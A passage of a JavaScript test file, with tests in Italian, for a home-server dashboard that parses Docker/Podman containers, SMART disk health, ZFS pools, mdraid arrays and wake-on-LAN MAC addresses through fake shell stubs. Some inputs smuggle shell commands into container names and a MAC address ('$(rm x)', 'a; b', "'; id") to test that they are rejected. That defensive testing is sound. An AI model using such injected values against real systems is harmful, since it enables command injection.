  const ps = ['{"ID":"a1","Names":"web","Image":"nginx:1@sha256:00","State":"running","Status":"Up 3 hours (unhealthy)","Ports":"0.0.0.0:80->80/tcp, [::]:80->80/tcp, 443/tcp","Labels":"x=1,com.docker.compose.project=sito,y=2"}', '{"ID":"b2","Names":"vecchio","Image":"redis","State":"exited","Status":"Exited (1) 2 days ago","Ports":"","Labels":""}', 'WARNING: niente', '{"ID":"c3","Names":"$(rm x)","State":"running","Status":"Up"}'].join('\n')
  const f = fake({ docker: `case "$1" in ps) ${heredoc(ps)};; stats) echo '{"Name":"web","CPUPerc":"1.50%","MemUsage":"20MiB / 1GiB"}';; logs) echo riga; echo male >&2;; *) echo "$2";; esac` }), l = P.boxes(f.run(P.BOXES))
  assert.deepEqual(l.map(b => [b.name, b.project, b.ports, b.image, P.boxL(b)]), [['vecchio', '', '', 'redis', 'warn'], ['web', 'sito', '80', 'nginx:1', 'bad']]); assert.deepEqual(P.boxUse(f.run(P.BOXUSE)).get('web'), { cpu: 1.5, mem: '20MiB' }); assert.equal(f.run(P.boxLogs(l[1])).out, 'riga\nmale\n')
  const a = P.boxDo(l[1], 'restart'); assert(a.script.includes(a.cmd)); assert.equal(f.run(a.script).code, 0); assert.match(f.log(), /docker restart web\n/); assert(!f.log().includes('sudo'), 'sudo solo se serve')
  // Senza permessi sul socket si passa da sudo; con Podman cambia il programma.
  const s = fake({ docker: '[ "$(tail -n 2 "$0.log" 2>/dev/null)" ]; case "$SU" in 1) echo ok;; *) echo "permission denied" >&2; exit 1;; esac', sudo: '[ "$1" = -n ] && shift; SU=1 exec "$@"' }); assert.equal(s.run(a.script).code, 0); assert.match(s.log(), /sudo -n docker restart web/)
  assert.equal(P.failed(fake({ docker: 'exit 0' }).run(a.script)), ''); assert.throws(() => P.boxDo({ ...l[0], name: 'a; b' }, 'stop'))
  const pod = P.boxes({ code: 0, err: '', out: '{"Id":"d4","Names":["pod"],"Image":"x","State":"running","Status":"Up","Ports":[{"host_port":8080,"container_port":80,"protocol":"tcp"}],"Labels":{"com.docker.compose.project":"p"}}' }); assert.deepEqual([pod[0].name, pod[0].project, pod[0].ports], ['pod', 'p', '8080'])
})
test('salute dei dischi', { skip: process.platform === 'win32' }, () => {
  const ssd = { device: { protocol: 'ATA' }, model_name: 'KINGSTON', serial_number: 's1', user_capacity: { bytes: 960e9 }, rotation_rate: 0, smart_status: { passed: true }, temperature: { current: 43 }, power_on_time: { hours: 9527 }, ata_smart_attributes: { table: [{ id: 5, name: 'Reallocated_Sector_Ct', value: 100, raw: { value: 3 } }, { id: 231, name: 'SSD_Life_Left', value: 95, raw: { value: 1 } }, { id: 197, name: 'x', value: 1, raw: { value: 2 ** 33 } }] } }
  const nvme = { device: { protocol: 'NVMe' }, model_name: 'Micron', serial_number: 's2', smart_status: { passed: false }, nvme_smart_health_information_log: { critical_warning: 0, media_errors: 7, percentage_used: 101, available_spare: 100, available_spare_threshold: 5 } }
  const f = fake({ smartctl: `case "$*" in --scan) echo '/dev/sda -d scsi # x'; echo '/dev/sdb -d sat # x'; echo '/dev/nvme0 -d nvme # x'; echo '/dev/sdc -d sat # x'; echo '/dev/sdd -d scsi # x';; *sda|*sdb) ${heredoc(JSON.stringify(ssd, null, 2))};; *nvme0) ${heredoc(JSON.stringify(nvme, null, 2))};; *sdc) echo '{"smartctl":{"messages":[{"string":"Device is in STANDBY mode, exit(2)"}]}}'; exit 2;; *) echo '{}'; exit 2;; esac`,
    zpool: `case "$1" in list) printf 'tank\\t1000\\t850\\tDEGRADED\\nrpool\\t10\\t1\\tONLINE\\n';; *) ${heredoc('  pool: tank\n state: DEGRADED\nstatus: One or more devices could not be opened.  Sufficient replicas exist for\n\tthe pool to continue.\naction: Attach\n  scan: scrub repaired 0B in 00:10:11 with 0 errors on Sun Dec 13 00:34:12 2026\nconfig:\n\n\tNAME  STATE\n\ttank  DEGRADED\n\nerrors: 3 data errors, use -v\n\n  pool: rpool\n state: ONLINE\nconfig:\n\n\tNAME\n\nerrors: No known data errors')};; esac` })
  const h = P.disks(f.run(P.DISKS)); assert.deepEqual(h.disks.map(d => [d.dev, d.kind, d.temp, d.hours, d.wear, d.ok, d.asleep, d.notes.map(n => n.level).join()]), [['/dev/sda', 'SSD', 43, 9527, 5, true, false, 'warn'], ['/dev/nvme0', 'NVMe', null, null, 101, false, false, 'bad,bad,bad'], ['/dev/sdc', '', null, null, null, null, true, '']])
  assert.match(f.log(), /smartctl -n standby -j -i -H -A \/dev\/sda\n/); assert.match(f.log(), /-A -d nvme \/dev\/nvme0/); assert.deepEqual(h.pools.map(p => [p.name, p.size, p.used, p.notes.length, p.scan.slice(0, 5)]), [['tank', 1000, 850, 2, 'scrub'], ['rpool', 10, 1, 0, '']]); assert.match(h.pools[0].notes[1].text, /3 data errors/); assert.equal(P.worst(h), 'bad')
  const md = P.disks({ code: 0, err: '', out: '@@nosmart\n@@noroot\n@@md\nPersonalities : [raid1]\nmd0 : active raid1 sdb1[1] sda1[0]\n      976 blocks super 1.2 [2/2] [UU]\nmd1 : active (auto-read-only) raid5 sdc[3](F) sdb[1]\n      976 blocks level 5, 512k chunk, algorithm 2 [3/2] [_UU]\n      [==>...]  recovery = 12.6% (1/9) finish=61.2min speed=1K/sec\nmd2 : inactive sdz[0](S)\n\nunused devices: <none>\n@@thin\n' })
  assert.deepEqual(md.raids, [{ name: 'md0', level: 'raid1', state: 'active', bad: false, busy: '' }, { name: 'md1', level: 'raid5', state: 'active', bad: true, busy: 'recovery 12.6% · 62 min' }, { name: 'md2', level: '', state: 'inactive', bad: true, busy: '' }]); assert(md.noSmart && md.noRoot && !md.thin.length)
  assert.deepEqual(P.panels(fake({ docker: '', zpool: '' }).run(P.PROBE)).filter(x => x !== 'pve'), ['docker', 'dischi']); assert.deepEqual(P.panels(fake({ 'systemd-detect-virt': 'case $1 in -cq) exit 0;; esac', podman: '' }).run(P.PROBE)), ['docker'])
})
test('accensione dalla rete', { skip: process.platform === 'win32' }, () => {
  for (const x of ['AA-BB-CC-DD-EE-0F', 'aabb.ccdd.ee0f', ' aa:bb:cc:dd:ee:0f ']) assert.equal(P.mac(x), 'aa:bb:cc:dd:ee:0f'); for (const x of ['', 'aa:bb', '00:00:00:00:00:00', 'gg:bb:cc:dd:ee:ff', "aa:bb:cc:dd:ee:ff'; id"]) assert.equal(P.mac(x), '')
  const f = fake({ wakeonlan: '' }); assert.equal(f.run(P.wakeFrom('aa:bb:cc:dd:ee:0f')).code, 0); assert.match(f.log(), /wakeonlan aa:bb:cc:dd:ee:0f/)
})
